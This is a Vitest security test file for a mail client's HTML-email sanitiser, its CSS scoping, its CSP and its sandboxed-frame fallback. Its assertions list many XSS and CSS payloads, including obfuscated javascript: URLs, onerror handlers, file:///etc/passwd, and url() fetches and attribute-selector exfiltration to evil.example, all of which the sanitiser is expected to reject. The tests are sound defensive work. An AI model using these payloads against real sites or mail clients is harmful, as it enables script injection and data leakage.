/**
 * Security of mail drawn in the page (MailBody.tsx) and of the sandboxed frame fallback.
 * Review and threat table: docs/dev/mail-rendering-security.md.
 *
 * The checker works on what the browser parsed: elements come in as { localName, namespaceURI,
 * attributes } with entities already decoded and names lower-cased, exactly as `Element` gives
 * them. Every case here must be a "problem" (→ sandboxed frame), never repaired.
 */
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";
import {
  ALLOWED_TAGS,
  cssDeclarationsProblem,
  frameDocument,
  INLINE_POLICY,
  inlineAllowed,
  MAIL_INLINE_CSS,
  mailCssProblem,
  mailElementProblem,
  neutraliseCss,
  pageBlocksInlineScript,
  safeHref,
  safeImageSrc,
  scopeMailCss,
  tidyBlockedImages,
  type ParsedElement,
} from "../src/features/mail/mailHtml";

const ORIGIN = "https://mail.example.org";
const XHTML = "http://www.w3.org/1999/xhtml";
const SVG = "http://www.w3.org/2000/svg";
const MATHML = "http://www.w3.org/1998/Math/MathML";

function el(localName: string, attrs: Record<string, string> = {}, namespaceURI: string | null = XHTML): ParsedElement {
  return { localName, namespaceURI, attributes: Object.entries(attrs).map(([name, value]) => ({ name, value })) };
}

const problem = (e: ParsedElement) => mailElementProblem(e, ORIGIN);
const cssProblem = (css: string) => mailCssProblem(css, ORIGIN);

const PROXY = "/api/v1/proxy/image?url=https%3A%2F%2Fcdn.example%2Fa.png&u=usr_1&exp=1&sig=abc";
const ATTACHMENT = "/api/v1/attachments/att_1?exp=1&sig=abc";
const PNG = "data:image/png;base64,iVBORw0KGgo=";

describe("security: what the engine emits is drawn in the page", () => {
  it("accepts ordinary sanitised mail", () => {
    expect(problem(el("p", { style: "color: red; font-size: 14px !important; margin: 0 0 12px" }))).toBeNull();
    expect(problem(el("a", { href: "https://example.com/x?y=1", target: "_blank", rel: "noopener noreferrer", title: "t" }))).toBeNull();
    expect(problem(el("a", { href: "mailto:a@example.com?subject=hi" }))).toBeNull();
    expect(problem(el("img", { src: PROXY, alt: "Logo", width: "120", height: "40" }))).toBeNull();
    expect(problem(el("img", { src: ATTACHMENT }))).toBeNull();
    expect(problem(el("img", { src: PNG }))).toBeNull();
    expect(problem(el("img", { src: `${ORIGIN}${ATTACHMENT}` }))).toBeNull();
    expect(problem(el("td", { bgcolor: "#ffffff", background: PROXY, align: "center", style: `background: url("${PROXY}") no-repeat` }))).toBeNull();
    expect(problem(el("ol", { type: "a", start: "3" }))).toBeNull();
    expect(problem(el("span", { class: "mc-img-off", role: "img", "aria-label": "Image not loaded: Logo" }))).toBeNull();
  });

  it("accepts ordinary sanitised stylesheets", () => {
    expect(cssProblem(".a{color: red}@media only screen and (max-width: 600px){.b{width: 100% !important}}@supports (display: grid){.c{display: grid}}")).toBeNull();
    expect(cssProblem(`td{background: url("${PROXY}")} .x{-webkit-text-size-adjust: 100%; font-family: "O'Reilly Sans", Arial}`)).toBeNull();
    expect(cssProblem("")).toBeNull();
  });
});

describe("security: script execution never reaches the page", () => {
  it("refuses script, frames, plugins, forms and document-level elements", () => {
    for (const tag of ["script", "iframe", "frame", "frameset", "object", "embed", "applet", "form", "input", "button", "textarea", "select", "option", "link", "meta", "base", "template", "slot", "noscript", "xmp", "plaintext", "noembed", "noframes", "title", "dialog", "portal", "fencedframe", "video", "audio", "source", "picture", "canvas", "map", "area", "style", "x-widget", "image"]) {
      expect(problem(el(tag)), tag).not.toBeNull();
    }
  });

  it("refuses SVG and MathML (namespace confusion), even with HTML-looking names", () => {
    expect(problem(el("svg", {}, SVG))).not.toBeNull();
    expect(problem(el("a", { href: "https://ok.example" }, SVG))).not.toBeNull();
    expect(problem(el("style", {}, SVG))).not.toBeNull();
    expect(problem(el("mtext", {}, MATHML))).not.toBeNull();
    expect(problem(el("p", {}, MATHML))).not.toBeNull();
    expect(problem(el("p", {}, null))).not.toBeNull();
  });

  it("refuses inline handlers in any spelling", () => {
    for (const name of ["onclick", "onerror", "onload", "onfocus", "onanimationstart", "ontoggle", "onpointerenter", "onbeforetoggle", "onclickx"]) {
      expect(problem(el("img", { src: PNG, [name]: "alert(1)" })), name).not.toBeNull();
    }
    expect(problem(el("img", { ONERROR: "alert(1)" }))).not.toBeNull();
  });

  it("refuses script and data URLs in links, whatever the casing, whitespace or entities", () => {
    // Values as the browser hands them over: entities decoded, nulls became U+FFFD.
    for (const href of ["javascript:alert(1)", "JaVaScRiPt:alert(1)", "  javascript:alert(1)", "\tjavascript:alert(1)", "java\tscript:alert(1)", "java\nscript:alert(1)", "\u0001javascript:alert(1)", "java�script:alert(1)", "vbscript:msgbox(1)", "livescript:x", "data:text/html,<script>alert(1)</script>", "data:text/html;base64,PHNjcmlwdD4=", "file:///etc/passwd", "blob:https://mail.example.org/1", "about:blank", "/settings", "//evil.example/x", "#top", "x-app:open", "https:", "cid:part1"]) {
      expect(safeHref(href), href).toBe(false);
      expect(problem(el("a", { href })), href).not.toBeNull();
    }
    expect(problem(el("div", { href: "https://ok.example" }))).not.toBeNull();
  });

  it("refuses attributes that load, run, navigate or reflect into the page", () => {
    for (const name of ["srcdoc", "formaction", "action", "ping", "srcset", "poster", "dynsrc", "lowsrc", "longdesc", "usemap", "data", "codebase", "xlink:href", "xmlns", "is", "slot", "popover", "popovertarget", "http-equiv", "content", "nonce", "integrity", "crossorigin", "referrerpolicy", "loading", "fetchpriority", "part", "exportparts", "shadowrootmode", "manifest", "cite"]) {
      expect(problem(el("div", { [name]: "x" })), name).not.toBeNull();
    }
  });

  it("refuses ids and names (DOM clobbering of app globals)", () => {
    expect(problem(el("img", { id: "mailclientDesktop" }))).not.toBeNull();
    expect(problem(el("a", { name: "__mcInlineScriptProbe" }))).not.toBeNull();
    expect(problem(el("form", { id: "x" }))).not.toBeNull();
  });

  it("refuses odd values on attributes the engine restricts", () => {
    expect(problem(el("a", { href: "https://ok.example", target: "_top" }))).not.toBeNull();
    expect(problem(el("a", { href: "https://ok.example", target: "_self" }))).not.toBeNull();
    expect(problem(el("a", { href: "https://ok.example", rel: "opener" }))).not.toBeNull();
    expect(problem(el("div", { class: 'x" onclick="y' }))).not.toBeNull();
    expect(problem(el("img", { width: "100;position:fixed" }))).not.toBeNull();
    expect(problem(el("input", { type: "text" }))).not.toBeNull();
    expect(problem(el("div", { type: "a" }))).not.toBeNull();
    expect(problem(el("blockquote", { type: "cite" }))).not.toBeNull();
    expect(problem(el("div", { title: "javascript:alert(1)" }))).not.toBeNull();
  });

  it("knows only the engine's element list", () => {
    expect([...ALLOWED_TAGS].filter((t) => /^(script|iframe|object|embed|form|input|button|textarea|select|svg|math|template|link|meta|base|style2)$/.test(t))).toEqual([]);
  });

  it("tidyBlockedImages cannot be used to smuggle markup in alt or style", () => {
    // The engine escapes < > " in attribute values (x/net/html, bluemonday), as here.
    const out = tidyBlockedImages(`<img alt="&quot;&gt;&lt;b onclick=alert(1)&gt;" width="40" height="40" style="color: red">`);
    // One element, nothing else: every "<" is the span's own tag (the alt text stays escaped).
    expect(out.match(/</g)).toHaveLength(2);
    expect(out).toMatch(/^<span class="mc-img-off"[^<]*<\/span>$/);
    // Raw markup the engine would never emit can be mangled by this text pass, but whatever
    // comes out is parsed and checked again before it is drawn: the handler sends it to the frame.
    const raw = tidyBlockedImages(`<img alt='"><img src=x onerror=alert(1)>' width="40">`);
    expect(raw).toMatch(/onerror/);
    expect(problem(el("img", { src: "x", onerror: "alert(1)" }))).not.toBeNull();
  });
});

describe("security: no remote loads and no tracking from the page", () => {
  it("lets images come only from the engine's proxy, attachments and inline raster data", () => {
    for (const src of ["https://tracker.example/p.gif", "http://tracker.example/p.gif", "//tracker.example/p.gif", "https://mail.example.org.evil.example/api/v1/proxy/image", "https://user@mail.example.org/api/v1/proxy/image", "/api/v1/auth/logout", "/api/v1/attachments/../auth/logout", "/api/v1/attachments/%2e%2e/auth/logout", "/api/v1/attachments/a/b", "/api/v1/proxy/image/../../settings", "\\\\evil.example\\x", "data:image/svg+xml;base64,PHN2Zz4=", "data:image/png,raw", "data:text/html,x", "javascript:alert(1)", "cid:logo@x", "blob:https://mail.example.org/1", "about:blank", ""]) {
      expect(safeImageSrc(src, ORIGIN), src).toBe(false);
      expect(problem(el("img", { src })), src).not.toBeNull();
      expect(problem(el("table", { background: src })), src).not.toBeNull();
    }
    expect(safeImageSrc(PROXY, "")).toBe(false);
    expect(problem(el("div", { src: PNG }))).not.toBeNull();
  });

  it("checks url() in style attributes too", () => {
    expect(cssDeclarationsProblem("background: url(https://tracker.example/p.gif)", ORIGIN)).not.toBeNull();
    expect(cssDeclarationsProblem("background-image: url('//tracker.example/p.gif')", ORIGIN)).not.toBeNull();
    expect(cssDeclarationsProblem("background: url(/api/v1/auth/logout)", ORIGIN)).not.toBeNull();
    expect(cssDeclarationsProblem("cursor: url(https://tracker.example/c.cur), auto", ORIGIN)).not.toBeNull();
    expect(cssDeclarationsProblem("background: URL( https://tracker.example/p.gif )", ORIGIN)).not.toBeNull();
    expect(cssDeclarationsProblem(`background: url(${PROXY})`, ORIGIN)).toBeNull();
    expect(problem(el("p", { style: "background:url(https://tracker.example/p.gif)" }))).not.toBeNull();
  });

  it("refuses every other way CSS can fetch: fonts, imports, image-set, variables, escapes", () => {
    for (const css of [
      "@import url(https://evil.example/x.css);",
      "@import 'x.css'; p{color:red}",
      "@font-face{font-family:x;src:url(https://evil.example/f.woff)} p{font-family:x}",
      "p{background:image-set('https://evil.example/x.png' 1x)}",
      "p{background:-webkit-image-set(url(https://evil.example/x.png) 1x)}",
      "p{--x:url(https://evil.example/);background:var(--x)}",
      "p{background:u\\72l(https://evil.example/x)}",
      "p{background:url(https://evil.example/x)}",
      "p{background:url(//evil.example/x)}",
      "p{background:cross-fade(url(a.png), url(b.png), 50%)}",
      "p{background:element(#x)}",
      "p{background:paint(x)}",
      "p{list-style:url(https://evil.example/x)}",
      "p{border-image:url(https://evil.example/x) 30}",
      "p{content:url(https://evil.example/x)}",
      "p{mask:url(https://evil.example/m.svg)}",
      "p{behavior:url(x.htc)}",
      "p{-moz-binding:url(x.xml#y)}",
      "p{width:expression(alert(1))}",
    ]) {
      expect(cssProblem(css), css).not.toBeNull();
    }
  });

  it("attribute-selector exfiltration has nowhere to send data", () => {
    expect(cssProblem('a[href^="https://bank.example/reset?t=a"]{background:url(https://evil.example/leak?a)}')).not.toBeNull();
    expect(cssProblem('input[value^="a"]{background:url(/api/v1/proxy/image?url=https%3A%2F%2Fevil.example%2Fa)}')).toBeNull();
    // ↑ only reachable through the engine's signed proxy (which the engine writes only when
    //   remote images are allowed for this sender) and only about the message itself: the
    //   message's rules apply inside its own shadow root, not to the app.
    expect(scopeMailCss('input[value^="a"]{color:red}')).toBe('.mc-body input[value^="a"]{color:red}');
  });
});

describe("security: mail CSS stays inside the message's box", () => {
  it("refuses selectors that leave the shadow root", () => {
    for (const css of [":host{position:fixed}", ":host(.mail-inline){transform:scale(9)}", ":host-context(body){color:red}", "::slotted(p){color:red}", "div::part(x){color:red}", "p /deep/ a{color:red}", "p >>> a{color:red}", "::backdrop{color:red}"]) {
      expect(cssProblem(css), css).not.toBeNull();
      expect(scopeMailCss(css), css).toBe("");
    }
  });

  it("refuses positioned overlays and the properties the engine never keeps", () => {
    for (const css of [
      ".o{position:fixed;inset:0;z-index:2147483647}",
      ".o{position:absolute}",
      ".o{position:sticky}",
      ".o{position: FIXED}",
      ".o{-webkit-position:fixed}",
      ".o{inset:0}",
      "p::after{content:'Verified sender'}",
      "p{animation:k 1s infinite}",
      "p{-webkit-animation:k 1s}",
      "p{transition:all 1s}",
      "p{filter:blur(2px)}",
      "p{backdrop-filter:blur(2px)}",
      "p{clip-path:inset(0)}",
      "p{pointer-events:none}",
      "p{user-select:none}",
      "p{contain:none}",
      "p{isolation:auto}",
      "p{zoom:10}",
      "p{will-change:transform}",
      "p{all:unset}",
      "@keyframes k{from{opacity:0}}",
      "@page{margin:0}",
      "@layer x{p{color:red}}",
      "@container (min-width:1px){p{color:red}}",
      "@property --x{syntax:'*'}",
      "@namespace svg url(http://www.w3.org/2000/svg);",
      "@media screen{@media screen{@media screen{@media screen{p{color:red}}}}}",
    ]) {
      expect(cssProblem(css), css).not.toBeNull();
    }
    expect(cssDeclarationsProblem("position: fixed; top: 0", ORIGIN)).not.toBeNull();
    expect(cssDeclarationsProblem("position: relative; top: -2px; z-index: 2", ORIGIN)).toBeNull();
  });

  it("refuses CSS that cannot have come from the engine: escapes, comments, markup, broken structure", () => {
    for (const css of ["p{color:\\72 ed}", "p{color:red}/* x */", "<!-- p{color:red} -->", "p{color:red}</style><img src=x onerror=alert(1)>", "p{color:red", "p{color:red}}", "} .mc-root{display:none}", "p;q{color:red}", "p{color:red;{}}", "p{color:\u0000red}", "p{font-family:'unclosed}", "stray text", "@media screen; p{color:red}", "p@x{color:red}", "p{url(x)}", "p{color}"]) {
      expect(cssProblem(css), css).not.toBeNull();
    }
  });

  it("puts every rule under the message's own box", () => {
    expect(scopeMailCss("body{margin:0}")).toBe(".mc-body{margin:0}");
    expect(scopeMailCss("html body table{width:100%}")).toBe(".mc-body table{width:100%}");
    expect(scopeMailCss(":root{color:red}")).toBe(".mc-body{color:red}");
    expect(scopeMailCss(".mc-root{transform:translateY(-500px)}")).toBe(".mc-body .mc-root{transform:translateY(-500px)}");
    expect(scopeMailCss("*{margin:0}")).toBe(".mc-body *{margin:0}");
    expect(scopeMailCss("> p{margin:0}")).toBe(".mc-body > p{margin:0}");
    expect(scopeMailCss(".mc-bodyx{margin:0}")).toBe(".mc-body .mc-bodyx{margin:0}");
    expect(scopeMailCss("@font-face{font-family:x} @keyframes k{} p{color:red}")).toBe(".mc-body p{color:red}");
  });

  it("the wrapper keeps paint containment and isolation (no overlay over the app)", () => {
    expect(MAIL_INLINE_CSS).toMatch(/\.mc-root\{[^}]*contain:paint/);
    expect(MAIL_INLINE_CSS).toMatch(/\.mc-root\{[^}]*isolation:isolate/);
    const appCss = readFileSync(fileURLToPath(new URL("../src/styles/app.css", import.meta.url)), "utf8");
    expect(appCss).toMatch(/\.mail-inline \{[^}]*contain: paint;[^}]*isolation: isolate;/s);
  });

  it("neutralises CSS for the frame's hidden measuring copy", () => {
    const out = neutraliseCss("p{background:url(https://evil.example/x)} q{background:IMAGE-SET('x' 1x)} @import 'y';");
    expect(out).not.toMatch(/url\(|image-set\(|@import/i);
  });
});

describe("security: the page's script policy is a precondition", () => {
  it("draws mail in the page only when inline script is proven blocked", () => {
    expect(inlineAllowed("sanitised", true)).toBe(true);
    expect(inlineAllowed("sanitised", false)).toBe(false);
    expect(inlineAllowed("simple", false)).toBe(false);
    expect(inlineAllowed("never", true)).toBe(false);
    // No DOM here: the probe cannot prove anything, so it says "not blocked" (→ frame).
    expect(pageBlocksInlineScript()).toBe(false);
    expect(INLINE_POLICY).toBe("sanitised");
  });

  it("the Hub and device engine policy blocks inline script and framing", () => {
    const go = readFileSync(fileURLToPath(new URL("../../../hub/internal/webui/webui.go", import.meta.url)), "utf8");
    const csp = /const CSP = ([\s\S]*?)\n\n/.exec(go)?.[1] ?? "";
    // WebAssembly only (hash-wasm's Argon2 for the encryption password); no eval of script.
    expect(csp).toContain("script-src 'self' 'wasm-unsafe-eval';");
    expect(csp).not.toMatch(/script-src[^;"]*'unsafe-(inline|eval)'/);
    expect(csp).toContain("object-src 'none'");
    expect(csp).toContain("frame-ancestors 'none'");
    expect(csp).toContain("base-uri 'self'");
  });

  it("index.html has no inline script", () => {
    const html = readFileSync(fileURLToPath(new URL("../index.html", import.meta.url)), "utf8");
    for (const m of html.matchAll(/<script\b([^>]*)>([\s\S]*?)<\/script>/gi)) {
      expect(m[1], "script without src").toMatch(/\ssrc=/);
      expect(m[2]!.trim()).toBe("");
    }
    expect(html).not.toMatch(/\son[a-z]+=/i);
  });
});

describe("security: the sandboxed frame fallback", () => {
  it("runs no script and shares no origin", () => {
    const src = readFileSync(fileURLToPath(new URL("../src/features/mail/HtmlFrame.tsx", import.meta.url)), "utf8");
    const sandbox = /<iframe[^>]*\ssandbox="([^"]*)"/.exec(src)?.[1];
    expect(sandbox).toBe("allow-popups allow-popups-to-escape-sandbox");
    expect(src).toMatch(/referrerPolicy="no-referrer"/);
    expect(src).toMatch(/setAttribute\("inert", ""\)/);
  });

  it("has its own policy: no script, images only from data, blob and the app", () => {
    const doc = frameDocument("<p>x</p>", ORIGIN);
    const csp = /Content-Security-Policy" content="([^"]*)"/.exec(doc)?.[1] ?? "";
    expect(csp).toContain("default-src 'none'");
    expect(csp).not.toMatch(/script-src|unsafe-eval/);
    expect(csp).toContain(`img-src data: blob: ${ORIGIN}`);
    expect(doc).toContain('<meta name="referrer" content="no-referrer">');
    expect(doc).toContain('<base target="_blank">');
  });
});
